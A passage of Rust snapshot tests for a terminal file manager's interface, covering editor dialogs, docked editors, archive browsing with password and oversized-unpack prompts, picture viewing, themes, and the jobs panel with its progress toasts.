    let Some(Msg::Pointer(word @ Pointer::EditorClick { line: 1, column: 4, select: false, word: true, .. })) =
        hit(&stage, at_dog, true)
    else {
        panic!("a double click on dog selects it");
    };
    stage.send(Msg::Pointer(word));
    assert_eq!(stage.state.editor.as_ref().unwrap().buffer.selected_text().as_deref(), Some("dog"));
    let at_menu = MouseEvent { row: 0, ..at_dog };
    assert!(
        !matches!(hit(&stage, at_menu, false), Some(Msg::Pointer(Pointer::Menu(_)))),
        "the menu behind the editor takes no clicks"
    );

    let find = hit(&stage, click(&screen, "Ctrl-R Replace"), false).unwrap();
    assert!(matches!(find, Msg::Key(KeyEvent { code: KeyCode::Char('r'), modifiers: KeyModifiers::CONTROL, .. })));
    stage.send(find);
    stage.send(key(KeyCode::Tab));
    chars("bird").for_each(|msg| {
        stage.send(msg);
    });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Replace with")?;
    check("editor_replace", &stage, buffer.clone())?;
    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let all = hit(&stage, click(&screen, "[ All ]"), false).unwrap();
    assert!(matches!(all, Msg::Pointer(Pointer::EditorControl(_, 3))));
    stage.send(all);
    let editor = stage.state.editor.as_ref().unwrap();
    assert_eq!(editor.buffer.text(), "cat Cat\ncat bird\n");
    assert!(editor.prompt.is_none(), "All closes the dialog");

    stage.send(key(KeyCode::Esc));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Save the changes to notes.txt?")?;
    check("editor_unsaved", &stage, buffer.clone())?;
    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let discard = hit(&stage, click(&screen, "[ Discard ]"), false).unwrap();
    stage.send(discard);
    assert!(stage.state.editor.is_none(), "Discard closes the editor");
    Ok(())
}

#[test]
fn panels_hold_editors_side_by_side_and_the_key_bar_follows_the_focus() -> Result<()> {
    use borg_core::{EditorSlot, Pointer, Side};
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = staged(Motion::STILL, QUIET, project(), CLOCK)?;
    let open = |stage: &mut Stage, side, path: &str, text: &str| {
        let stamp = borg_core::FileStamp { len: text.len() as u64, modified: None, inode: 1 };
        let file = borg_core::EditorFile { path: path.into(), text: text.into(), stamp };
        borg_core::update(&mut stage.state, Msg::EditorOpened(EditorSlot::Panel(side), Ok(file)), stage.started);
    };
    let main = "fn main() {\n    println!(\"Borg\");\n}\n";
    open(&mut stage, Side::Left, "/home/me/projects/borg/src/main.rs", main);
    open(&mut stage, Side::Right, "/home/me/projects/borg/Cargo.toml", "[package]\nname = \"borg\"\n");
    stage.send(key(KeyCode::Down)).send(Msg::Key(KeyEvent::new(KeyCode::End, KeyModifiers::SHIFT)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "F6Switch")?;
    ensure_text(&buffer, "Ctrl-C Copy")?;
    check("docked_editors", &stage, buffer.clone())?;

    let screen = Snapshot::from_buffer(buffer, &stage.palette, None);
    let at = |text: &str| {
        let (column, row) =
            screen.find(text).unwrap_or_else(|| panic!("{text} on screen\n{}", screen.lines().join("\n")));
        MouseEvent { kind: MouseEventKind::Down(MouseButton::Left), column, row, modifiers: KeyModifiers::NONE }
    };
    let hit = |stage: &Stage, event| borg_ui::mouse_input(&stage.state, event, false, stage.started);
    assert!(matches!(hit(&stage, at("F6Switch")), Some(Msg::Key(KeyEvent { code: KeyCode::F(6), .. }))));
    let Some(Msg::Pointer(click @ Pointer::EditorClick { slot: EditorSlot::Panel(Side::Left), line: 1, .. })) =
        hit(&stage, at("println"))
    else {
        panic!("a click in the left editor places its cursor");
    };
    stage.send(Msg::Pointer(click));
    assert_eq!(stage.state.active, Side::Left);

    // The Replace dialog takes the room its buttons need, past the panel's edge.
    stage.send(key(KeyCode::F(4)));
    let screen = Snapshot::from_buffer(stage.render(stage.started)?, &stage.palette, None);
    let (column, row) = screen.find("[ Close ]").unwrap_or_else(|| panic!("{}", screen.lines().join("\n")));
    let close =
        MouseEvent { kind: MouseEventKind::Down(MouseButton::Left), column, row, modifiers: KeyModifiers::NONE };
    let close = hit(&stage, close).unwrap();
    assert!(matches!(close, Msg::Pointer(Pointer::EditorControl(EditorSlot::Panel(Side::Left), _))));
    stage.send(close);
    assert!(stage.state.docked[0].as_ref().is_some_and(|editor| editor.prompt.is_none()), "Close closes the dialog");

    stage.send(key(KeyCode::Esc));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "F5Copy")?;
    ensure_text(&buffer, "Cargo.toml")?;
    assert!(stage.state.docked[0].is_none() && stage.state.docked[1].is_some());
    Ok(())
}

#[test]
fn empty_folders_flash_now_and_then_and_remember_patrick_stewart_on_october_28() -> Result<()> {
    let mut stage = staged(Motion::STILL, QUIET, Vec::new(), CLOCK)?;
    let buffer = stage.render(stage.started + Duration::from_secs(2))?;
    ensure_text(&buffer, "empty")?;
    check("empty_folder", &stage, buffer)?;
    let flash = (0..600)
        .map(|step| step as f32 * 0.05)
        .find(|t| borg_core::empty_glitch(*t).is_some_and(|progress| progress < 0.2))
        .context("a flash within half a minute")?;
    let buffer = stage.render(stage.started + Duration::from_secs_f32(flash))?;
    check("empty_folder_flash", &stage, buffer)?;
    let mut stage = staged(Motion::STILL, QUIET, Vec::new(), "2026-10-28T12:00:00+00:00[UTC]")?;
    let buffer = stage.render(stage.started + Duration::from_secs_f32(flash))?;
    ensure_text(&buffer, "In memory of Sir Patrick Stewart")?;
    check("empty_folder_remembrance", &stage, buffer)?;
    let large = GridSize { cols: 150, rows: 52 };
    let settings = Settings { motion: Motion::STILL, preferences: QUIET, ..Settings::default() };
    let dirs = [PathBuf::from("/home/me/projects/borg"), PathBuf::from("/var/log")];
    let mut stage = Stage::new(dirs, [Vec::new(), logs()], large, settings, "2026-10-28T12:00:00+00:00[UTC]".parse()?)?;
    let buffer = stage.render(stage.started)?;
    check("empty_folder_remembrance_portrait", &stage, buffer)?;
    let classic = stage.state.appearance.choices().iter().position(|c| c.id == "classic").unwrap_or_default();
    stage.state.appearance.select(classic, stage.started, Duration::ZERO);
    let buffer = stage.render(stage.started)?;
    check("empty_folder_remembrance_classic", &stage, buffer)
}

#[test]
fn loading_shows_spinner_and_comet() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(key(KeyCode::Down));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), stage.started);
    let Some(borg_core::Effect::List { side, generation, .. }) = effects.into_iter().next() else {
        anyhow::bail!("entering a folder must list it");
    };
    stage.send(Msg::Batch { side, generation, entries: logs() });
    let quick = Snapshot::from_buffer(stage.render(stage.started + Duration::from_millis(450))?, &stage.palette, None);
    anyhow::ensure!(!quick.contains("loading…"), "work shorter than the spinner delay shows no spinner");
    let buffer = stage.render(stage.started + Duration::from_millis(800))?;
    ensure_text(&buffer, "loading…")?;
    check("loading", &stage, buffer)
}

#[test]
fn entering_a_folder_shows_the_new_listing_at_once() -> Result<()> {
    let mut stage = stage(SIZE, Motion::LOCAL)?;
    stage.send(key(KeyCode::Down));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), stage.started);
    let Some(borg_core::Effect::List { side, generation, .. }) = effects.into_iter().next() else {
        anyhow::bail!("entering a folder must list it");
    };
    stage.send(Msg::Batch { side, generation, entries: logs() });
    stage.send(Msg::Listed { side, generation, error: None });
    let early = describe(&stage.render(stage.started + Motion::LOCAL.fade / 3)?);
    let late = describe(&stage.render(stage.started + Motion::LOCAL.fade * 2)?);
    anyhow::ensure!(early == late, "the listing must not animate in:\n{early}");
    Ok(())
}

fn releases() -> Vec<Entry> {
    (1..=RELEASES).map(|i| entry(&format!("release-{i:02}"), EntryKind::Dir, 4096, RECENT, false)).collect()
}

fn list_after(stage: &mut Stage, msg: Msg, entries: Vec<Entry>) -> Result<()> {
    let effects = borg_core::update(&mut stage.state, msg, stage.started);
    let Some(borg_core::Effect::List { side, generation, .. }) =
        effects.into_iter().find(|effect| matches!(effect, borg_core::Effect::List { .. }))
    else {
        anyhow::bail!("the key must list a folder");
    };
    stage.send(Msg::Batch { side, generation, entries });
    stage.send(Msg::Listed { side, generation, error: None });
    Ok(())
}

#[test]
fn leaving_a_folder_shows_the_parent_as_it_was_when_entered() -> Result<()> {
    let mut stage = staged(Motion::STILL, QUIET, releases(), CLOCK)?;
    for _ in 0..RELEASES * 3 / 4 {
        stage.send(key(KeyCode::Down));
    }
    for _ in 0..RELEASES / 8 {
        stage.send(key(KeyCode::Up));
    }
    let entered = describe(&stage.render(stage.started)?);
    list_after(&mut stage, key(KeyCode::Enter), logs())?;
    list_after(&mut stage, key(KeyCode::Enter), releases())?;
    let buffer = stage.render(stage.started)?;
    anyhow::ensure!(describe(&buffer) == entered, "the parent must look as it did:\n{entered}");
    check("returned_to_parent", &stage, buffer)
}

#[test]
fn menu_opens_immediately() -> Result<()> {
    let mut stage = stage(SIZE, Motion::LOCAL)?;
    stage.send(key(KeyCode::F(2)));
    let buffer = stage.render(stage.started + Motion::LOCAL.fade / 3)?;
    check("menu_immediate", &stage, buffer)
}

#[test]
fn without_truecolor_every_colour_is_indexed() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.state.settings.truecolor = false;
    let neon = stage.state.appearance.choices().iter().position(|c| c.id == "neon").unwrap_or_default();
    stage.state.appearance.select(neon, stage.started, Duration::ZERO);
    stage.send(key(KeyCode::F(8)));
    let buffer = stage.render(stage.started)?;
    let truecolor = buffer.content.iter().any(|cell| {
        matches!(cell.fg, ratatui::style::Color::Rgb(..)) || matches!(cell.bg, ratatui::style::Color::Rgb(..))
    });
    anyhow::ensure!(!truecolor, "256-colour terminals must not receive 24-bit colours");
    Ok(())
}

fn ensure_text(buffer: &Buffer, needle: &str) -> Result<()> {
    let text = describe(buffer);
    anyhow::ensure!(text.contains(needle), "expected {needle:?} in\n{text}");
    Ok(())
}

fn ensure_no_text(buffer: &Buffer, needle: &str) -> Result<()> {
    let text = describe(buffer);
    anyhow::ensure!(!text.contains(needle), "expected no {needle:?} in\n{text}");
    Ok(())
}

#[test]
fn dialogs_close_immediately() -> Result<()> {
    let mut stage = stage(SIZE, Motion::LOCAL)?;
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::F(8)));
    let closing = stage.started + Motion::LOCAL.fade;
    borg_core::update(&mut stage.state, key(KeyCode::Esc), closing);
    let buffer = stage.render(closing + Motion::LOCAL.fade / 3)?;
    check("dialog_closed", &stage, buffer)
}

fn sunset(width: u32, height: u32) -> Result<borg_gfx::Picture> {
    let pixel = |x: u32, y: u32| {
        let t = y as f32 / height as f32;
        let (dx, dy) = (x as f32 - width as f32 * 0.5, y as f32 - height as f32 * 0.62);
        let sun = (dx * dx + dy * dy).sqrt() < height as f32 * 0.22;
        let sky = [255.0 * (0.25 + 0.75 * t), 80.0 + 60.0 * t, 160.0 * (1.0 - t) + 40.0];
        let [r, g, b] = if sun { [255.0, 210.0, 90.0] } else { sky };
        [r as u8, g as u8, b as u8, u8::MAX]
    };
    let rgba = (0..height).flat_map(|y| (0..width).flat_map(move |x| pixel(x, y))).collect();
    Ok(borg_gfx::Picture::from_rgba(width, height, rgba)?)
}

/// Shows `viewer` as if the file it holds had been asked for and loaded.
fn opened(stage: &mut Stage, viewer: borg_core::Viewer) {
    stage.state.opening = viewer.path().map(PathBuf::from);
    stage.send(Msg::Opened(viewer));
}

fn open_picture(stage: &mut Stage) -> Result<()> {
    let image =
        borg_core::Image { picture: sunset(320, 180)?, original: (3840, 2160), format: "jpg", bytes: 2_411_724 };
    let path = PathBuf::from("/home/me/projects/borg/sunset.jpg");
    opened(stage, borg_core::Viewer::new(path, borg_core::Content::Image(image)));
    Ok(())
}

#[test]
fn picture_viewer_draws_half_blocks_without_graphics() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    open_picture(&mut stage)?;
    let (buffer, placements) = stage.compose(stage.started)?;
    anyhow::ensure!(placements.is_empty(), "cells mode must not place images");
    ensure_text(&buffer, "3840×2160 · JPG · 2.3M")?;
    check("picture_cells", &stage, buffer)
}

#[test]
fn picture_viewer_places_pixels_with_graphics() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.pixels = borg_ui::Pixels::Pictures;
    open_picture(&mut stage)?;
    let (buffer, placements) = stage.compose(stage.started)?;
    anyhow::ensure!(placements.len() == 1, "expected one placement, got {placements:?}");
    anyhow::ensure!(!describe(&buffer).contains('▀'), "pixel mode must leave the picture area to the terminal");
    check_with("picture_pixels", &stage, buffer, placements)
}

#[test]
fn nerd_font_icons() -> Result<()> {
    let mut stage = staged(Motion::STILL, Preferences { nerd_font: true, ..QUIET }, project(), CLOCK)?;
    let neon = stage.state.appearance.choices().iter().position(|c| c.id == "neon").unwrap_or_default();
    stage.state.appearance.select(neon, stage.started, Duration::ZERO);
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down));
    let buffer = stage.render(stage.started)?;
    check("icons", &stage, buffer)
}

#[test]
fn quick_find_highlights_matches() -> Result<()> {
    let mut stage = staged(Motion::STILL, Preferences { nerd_font: true, ..QUIET }, project(), CLOCK)?;
    stage.send(ctrl('s'));
    chars("o").for_each(|msg| {
        stage.send(msg);
    });
    stage.send(key(KeyCode::Down));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Find  o")?;
    ensure_text(&buffer, " 2/4 ")?;
    check("quick_find", &stage, buffer)
}

fn select_theme(stage: &mut Stage, id: &str) {
    let index = stage.state.appearance.choices().iter().position(|c| c.id == id).unwrap_or_default();
    stage.state.appearance.select(index, stage.started, Duration::ZERO);
}

#[test]
fn graphics_enabled_panels_and_dialogs_use_only_terminal_cells() -> Result<()> {
    let mut stage = staged(Motion::STILL, Preferences { nerd_font: true, ..QUIET }, project(), CLOCK)?;
    stage.pixels = borg_ui::Pixels::Pictures;
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down));
    for id in ["neon", "midnight"] {
        select_theme(&mut stage, id);
        let (buffer, placements) = stage.compose(stage.started)?;
        anyhow::ensure!(placements.is_empty(), "panels must not transmit images");
        anyhow::ensure!(
            describe(&buffer)
                .lines()
                .nth(usize::from(stage.state.layout(stage.started).panels[0].y))
                .unwrap_or_default()
                .contains('╭')
        );
    }
    stage.send(key(KeyCode::F(8)));
    let (buffer, placements) = stage.compose(stage.started)?;
    anyhow::ensure!(placements.is_empty(), "dialogs must not transmit images");
    ensure_text(&buffer, "Delete")?;
    Ok(())
}

/// Long enough after the last keystroke for the password field to calm down.
const PASSWORD_SETTLED: Duration = Duration::from_millis(1300);
const ARCHIVE: &str = "/home/me/projects/borg/site.zip";
const GIB: u64 = 1 << 30;
const MIB: u64 = 1 << 20;

fn archive_stage() -> Result<Stage> {
    let left = vec![
        entry("docs", EntryKind::Dir, 4096, OLD, false),
        entry("site.zip", EntryKind::File, 42_000_000, RECENT, false),
    ];
    staged(Motion::STILL, QUIET, left, CLOCK)
}

/// Enter on the archive, and the listing it asks for.
fn open_archive(stage: &mut Stage) -> Result<(borg_core::Side, u64)> {
    stage.send(key(KeyCode::End));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), stage.started);
    effects
        .into_iter()
        .find_map(|effect| match effect {
            borg_core::Effect::List { side, generation, .. } => Some((side, generation)),
            _ => None,
        })
        .context("Enter on an archive must list it")
}

fn archive_entries() -> Vec<Entry> {
    let usage = borg_vfs::FolderUsage { files: 12, folders: 2, ..Default::default() };
    vec![
        Entry { usage: Some(usage), ..entry("docs", EntryKind::Dir, 1_480_000, OLD, false) },
        entry("index.html", EntryKind::File, 18_400, RECENT, false),
        entry("readme.md", EntryKind::File, 2_100, RECENT, false),
    ]
}

#[test]
fn an_archive_reads_opens_asks_for_its_password_and_warns_before_unpacking() -> Result<()> {
    let mut stage = archive_stage()?;
    let (side, generation) = open_archive(&mut stage)?;
    stage.send(Msg::ArchiveReading { side, generation, read: 18_000_000, total: 42_000_000 });
    let buffer = stage.render(stage.started + Duration::from_millis(800))?;
    ensure_text(&buffer, "site.zip")?;
    check("archive_reading", &stage, buffer)?;

    let format = borg_archive::Format::Zip;
    stage.send(Msg::ArchiveOpened { side, generation, format, left_out: 0 });
    stage.send(Msg::Batch { side, generation, entries: archive_entries() });
    stage.send(Msg::Listed { side, generation, error: None });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "▤ zip")?;
    ensure_text(&buffer, "readme.md")?;
    check("archive_panel", &stage, buffer)?;

    stage.send(key(KeyCode::End)).send(key(KeyCode::F(5)));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), stage.started);
    let id = effects
        .iter()
        .find_map(|effect| match effect {
            borg_core::Effect::StartUnpack { id, .. } => Some(*id),
            _ => None,
        })
        .context("F5 in an archive must unpack")?;
    let expand = borg_jobs::Ask::Expand {
        archive: PathBuf::from(ARCHIVE),
        packed: 42_000_000,
        unpacked: 64 * GIB,
        files: 250_000,
    };
    stage.send(Msg::Job { id, event: borg_jobs::Event::Asking(expand) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Unpack anyway")?;
    check("archive_expand", &stage, buffer)?;

    stage.send(key(KeyCode::Char('u')));
    let room = borg_jobs::Ask::Room { target: PathBuf::from("/var/log"), needed: 64 * GIB, free: 12 * GIB };
    stage.send(Msg::Job { id, event: borg_jobs::Event::Asking(room) });
    let buffer = stage.render(stage.started)?;
    check("archive_room", &stage, buffer)?;

    stage.send(key(KeyCode::Char('u')));
    let slow = borg_jobs::Ask::Slow {
        path: PathBuf::from(ARCHIVE),
        file: true,
        bytes: 64 * GIB,
        estimate: Duration::from_secs(25 * 60),
        kind: borg_drives::DriveKind::HardDrive,
    };
    stage.send(Msg::Job { id, event: borg_jobs::Event::Asking(slow) });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "About 25 minutes for 64G on a hard drive.")?;
    ensure_text(&buffer, "Always for this file")?;
    check("archive_slow", &stage, buffer)?;

    let (stage, buffer) = typed_password("hunter2")?;
    anyhow::ensure!(!describe(&buffer).contains("hunter2"), "the password must stay hidden");
    let (_, other) = typed_password("letmein")?;
    anyhow::ensure!(other == buffer, "the noise must not depend on what was typed");
    check("archive_password", &stage, buffer)
}

#[test]
fn a_long_job_question_for_a_save_waits_behind_a_toast_then_shows_over_the_editor() -> Result<()> {
    use borg_core::{EditorFile, EditorSlot, FileStamp, PackedFile};
    let mut stage = archive_stage()?;
    let (side, generation) = open_archive(&mut stage)?;
    stage.send(Msg::ArchiveOpened { side, generation, format: borg_archive::Format::Zip, left_out: 0 });
    stage.send(Msg::Batch { side, generation, entries: archive_entries() });
    stage.send(Msg::Listed { side, generation, error: None });
    stage.send(key(KeyCode::End)).send(key(KeyCode::F(4)));
    let slot = EditorSlot::Screen;
    let scratch = PathBuf::from("/run/borg/archive-view/edit-1/readme.md");
    let text = "# Site\n\nRead me first.\n";
    let stamp = FileStamp { len: text.len() as u64, modified: None, inode: 1 };
    let shown = PathBuf::from(ARCHIVE).join("readme.md");
    let packed = PackedFile { archive: PathBuf::from(ARCHIVE), password: None, entry: "readme.md".into(), shown };
    let file = EditorFile { path: scratch, text: text.into(), stamp };
    stage.send(Msg::ArchiveEditorOpened { slot, packed, result: Ok(file) });
    stage.send(key(KeyCode::F(2)));
    let effects = borg_core::update(&mut stage.state, Msg::EditorSaved(slot, Ok(stamp)), stage.started);
    let id = effects
        .iter()
        .find_map(|effect| match effect {
            borg_core::Effect::StartRewrite { id, .. } => Some(*id),
            _ => None,
        })
        .context("a save in an archive must start a job")?;
    let slow = borg_jobs::Ask::Slow {
        path: PathBuf::from(ARCHIVE),
        file: true,
        bytes: 42_000_000,
        estimate: Duration::from_secs(3 * 60),
        kind: borg_drives::DriveKind::Network,
    };
    stage.send(Msg::Job { id, event: borg_jobs::Event::Asking(slow) });
    let buffer = stage.render(stage.started)?;
    ensure_no_text(&buffer, "Always for this file")?;
    ensure_text(&buffer, "Save waits for you")?;
    ensure_no_text(&buffer, "Alt-J")?;
    check("archive_save_slow_toast_over_editor", &stage, buffer)?;
    let rested = stage.started + Duration::from_secs(2);
    borg_core::update(&mut stage.state, Msg::Tick, rested);
    let buffer = stage.render(rested)?;
    ensure_text(&buffer, "Read me first.")?;
    ensure_text(&buffer, "Always for this file")?;
    check("archive_save_slow_over_editor", &stage, buffer)
}

/// The password prompt after typing `password`, drawn once its flare has passed.
fn typed_password(password: &str) -> Result<(Stage, Buffer)> {
    let mut stage = archive_stage()?;
    let (side, generation) = open_archive(&mut stage)?;
    stage.send(Msg::ArchiveLocked { side, generation, wrong: true });
    for msg in chars(password) {
        stage.send(msg);
    }
    let buffer = stage.render(stage.started + PASSWORD_SETTLED)?;
    Ok((stage, buffer))
}

#[test]
fn leaving_a_folder_of_an_archive_that_went_away_returns_beside_it() -> Result<()> {
    const GONE: &str = "No such file or directory (os error 2)";
    let mut stage = archive_stage()?;
    let (side, generation) = open_archive(&mut stage)?;
    stage.send(Msg::ArchiveOpened { side, generation, format: borg_archive::Format::Zip, left_out: 0 });
    stage.send(Msg::Batch { side, generation, entries: archive_entries() });
    stage.send(Msg::Listed { side, generation, error: None });
    stage.send(key(KeyCode::Home)).send(key(KeyCode::Down));
    list_after(&mut stage, key(KeyCode::Enter), vec![entry("guide.md", EntryKind::File, 2_100, RECENT, false)])?;

    let effects = borg_core::update(&mut stage.state, key(KeyCode::Left), stage.started);
    let (side, generation) = effects
        .into_iter()
        .find_map(|effect| match effect {
            borg_core::Effect::List { side, generation, .. } => Some((side, generation)),
            _ => None,
        })
        .context("leaving the folder must list the archive's top")?;
    let left = vec![entry("docs", EntryKind::Dir, 4096, OLD, false)];
    list_after(&mut stage, Msg::Listed { side, generation, error: Some(GONE.into()) }, left)?;
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, GONE)?;
    anyhow::ensure!(!describe(&buffer).contains("▤ zip"), "the panel must leave the archive");
    check("archive_gone", &stage, buffer)
}

fn running_copy(stage: &mut Stage) -> Result<u64> {
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Down));
    stage.send(key(KeyCode::F(5)));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), stage.started);
    let Some(borg_core::Effect::StartJob { id, .. }) = effects.first() else { anyhow::bail!("copy must start a job") };
    let progress = borg_jobs::Progress {
        done: borg_jobs::Totals { files: 41, bytes: 1_610_612_736 },
        total: borg_jobs::Totals { files: 120, bytes: 4_294_967_296 },
        current: PathBuf::from("/home/me/projects/borg/build.sh"),
    };
    stage.send(Msg::Job { id: *id, event: borg_jobs::Event::Progress(progress) });
    Ok(*id)
}

#[test]
fn copy_job_progress_and_conflict() -> Result<()> {
    let mut stage = stage_with(SIZE, Motion::STILL, NO_HIDDEN)?;
    let id = running_copy(&mut stage)?;
    let later = stage.started + Duration::from_secs(20);
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "Copying 37% · 77M/s · 0:34")?;
    ensure_text(&buffer, "Alt-J Copying 37%")?;
    let shot = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    let (column, row) = shot.find("Alt-J Copying").unwrap();
    let click = crossterm::event::MouseEvent {
        column,
        row,
        kind: crossterm::event::MouseEventKind::Down(crossterm::event::MouseButton::Left),
        modifiers: KeyModifiers::NONE,
    };
    assert!(matches!(
        borg_ui::mouse_input(&stage.state, click, false, later),
        Some(Msg::Pointer(borg_core::Pointer::Action(borg_core::Action::Jobs)))
    ));
    check("job_progress", &stage, buffer)?;

    let ask = borg_jobs::Ask::Conflict {
        source: PathBuf::from("/home/me/projects/borg/build.sh"),
        target: PathBuf::from("/var/log/build.sh"),
        sizes: (310, 128),
        newer: true,
    };
    stage.send(Msg::Job { id, event: borg_jobs::Event::Asking(ask) });
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "Overwrite all")?;
    ensure_text(&buffer, "Alt-J Waiting for you")?;
    let shot = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    check("job_conflict", &stage, buffer)?;

    let (column, row) = shot.find("[ Skip ]").unwrap();
    let skip = borg_ui::mouse_input(&stage.state, crossterm::event::MouseEvent { column, row, ..click }, false, later);
    assert!(matches!(skip, Some(Msg::Key(KeyEvent { code: KeyCode::Char('s'), .. }))), "{skip:?}");
    stage.send(skip.unwrap());
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('j'), KeyModifiers::ALT)));
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "Space Fold · P Pause · C Cancel")?;
    let shot = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    let at = |text: &str| {
        let (column, row) = shot.find(text).unwrap_or_else(|| panic!("{text:?} in\n{}", describe(&buffer)));
        borg_ui::mouse_input(&stage.state, crossterm::event::MouseEvent { column, row, ..click }, false, later)
    };
    assert!(
        matches!(at("▾ Copy"), Some(Msg::Pointer(borg_core::Pointer::DialogRow(0)))),
        "a job that asked stays unfolded"
    );
    assert!(matches!(at("C Cancel"), Some(Msg::Key(KeyEvent { code: KeyCode::Char('c'), .. }))));
    let beside = crossterm::event::MouseEvent { column: 0, row: SIZE.rows - 1, ..click };
    assert!(
        matches!(
            borg_ui::mouse_input(&stage.state, beside, false, later),
            Some(Msg::Pointer(borg_core::Pointer::DismissDialog))
        ),
        "a click beside the jobs panel closes it"
    );
    check("job_list", &stage, buffer)
}

/// A wide screen with a copy and a folder size count running, and a search that found three
/// files and a move that failed.
fn busy_jobs(stage: &mut Stage) -> Result<()> {
    use borg_core::{ResultSource, SearchProgress, SearchRequest, Side};
    let copy = running_copy(stage)?;
    stage.send(key(KeyCode::Down));
    stage.send(key(KeyCode::F(6)));
    let effects = borg_core::update(&mut stage.state, key(KeyCode::Enter), stage.started);
    let Some(borg_core::Effect::StartJob { id: moved, .. }) = effects.first().cloned() else {
        anyhow::bail!("a move must start a job")
    };
    let failed = borg_jobs::Outcome::Failed("No space left on device".into());
    stage.send(Msg::Job { id: moved, event: borg_jobs::Event::Finished(failed) });
    stage.send(key(KeyCode::Tab));
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Char('i'), KeyModifiers::ALT)));
    let sizes = stage.state.sizing.as_ref().map(|scan| scan.id).context("Alt-I counts sizes")?;
    let progress = SearchProgress { visited: 41_230, ..Default::default() };
    stage.send(Msg::SizeProgress { id: sizes, progress });
    stage.send(key(KeyCode::Tab));
    let request = SearchRequest {
        typos: false,
        skip: None,
        root: "/home/me/projects".into(),
        query: "*.log".into(),
        hidden: false,
        options: Default::default(),
    };
    stage.state.result_history[0] = Some(stage.state.panels[0].clone());
    stage.state.panels[0].open_results(ResultSource::Search { request, progress: Default::default() }, Vec::new(), 70);
    stage.state.panels[0].begin_search(70);
    stage.send(Msg::Tick);
    let found = ["build.log", "test.log", "deploy.log"].map(|name| {
        let mut file = entry(name, EntryKind::File, 4_096, RECENT, false);
        file.source = Some(PathBuf::from("/home/me/projects/borg").join(name));
        file
    });
    stage.send(Msg::Batch { side: Side::Left, generation: 70, entries: found.to_vec() });
    let progress = SearchProgress { visited: 9_812, ..Default::default() };
    stage.send(Msg::SearchProgress { side: Side::Left, generation: 70, progress });
    stage.send(Msg::Listed { side: Side::Left, generation: 70, error: None });
    anyhow::ensure!(stage.state.jobs.iter().any(|job| job.id == copy && job.running()), "the copy still runs");
    anyhow::ensure!(stage.state.jobs.len() == 4, "four jobs: {:?}", stage.state.jobs);
    Ok(())
}

#[test]
fn the_jobs_panel_folds_and_unfolds_every_kind_of_job() -> Result<()> {
    let mut stage = stage_with(GridSize { cols: 120, rows: 30 }, Motion::STILL, NO_HIDDEN)?;
    busy_jobs(&mut stage)?;
    let later = stage.started + Duration::from_secs(20);
    borg_core::update(&mut stage.state, Msg::Key(KeyEvent::new(KeyCode::Char('j'), KeyModifiers::ALT)), later);
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "Jobs · 2 running · 2 done")?;
    ensure_text(&buffer, "Found 3 items")?;
    ensure_text(&buffer, "41230 folders")?;
    check("jobs_panel_folded", &stage, buffer)?;

    stage.send(key(KeyCode::Char('*')));
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "[ P Pause ]")?;
    ensure_text(&buffer, "No space left on device")?;
    let shot = Snapshot::from_buffer(buffer.clone(), &stage.palette, None);
    let (column, row) = shot.find("[ P Pause ]").context("the selected job's buttons")?;
    let click = crossterm::event::MouseEvent {
        column: column + 2,
        row,
        kind: crossterm::event::MouseEventKind::Down(crossterm::event::MouseButton::Left),
        modifiers: KeyModifiers::NONE,
    };
    let pressed = borg_ui::mouse_input(&stage.state, click, false, later);
    assert!(matches!(pressed, Some(Msg::Key(KeyEvent { code: KeyCode::Char('p'), .. }))), "{pressed:?}");
    check("jobs_panel_unfolded", &stage, buffer)
}

#[test]
fn toasts_stack_in_the_corner_and_a_finished_one_offers_its_result() -> Result<()> {
    let mut stage = stage_with(GridSize { cols: 120, rows: 30 }, Motion::STILL, NO_HIDDEN)?;
    busy_jobs(&mut stage)?;
    let buffer = stage.render(stage.started + Duration::from_secs(2))?;
    ensure_text(&buffer, "✓ Found 3 items")?;
    ensure_text(&buffer, "▶ Folder sizes")?;
    ensure_no_text(&buffer, "Moving failed")?;
    check("job_toasts", &stage, buffer)?;
    let buffer = stage.render(stage.started + Duration::from_secs(7))?;
    ensure_text(&buffer, "✗ Moving failed: No space left")?;
    ensure_no_text(&buffer, "Found 3 items")?;

    let mut stage = stage_with_one_copy()?;
    let shown = stage.started + Duration::from_secs(1);
    let buffer = stage.render(shown)?;
    ensure_text(&buffer, "Copied 1 file")?;
    ensure_text(&buffer, "Alt-G Open · Alt-X Close")?;
    ensure_closes_by_its_mark(&mut stage, &buffer, shown)?;
    check("job_toast_finished", &stage, buffer)?;

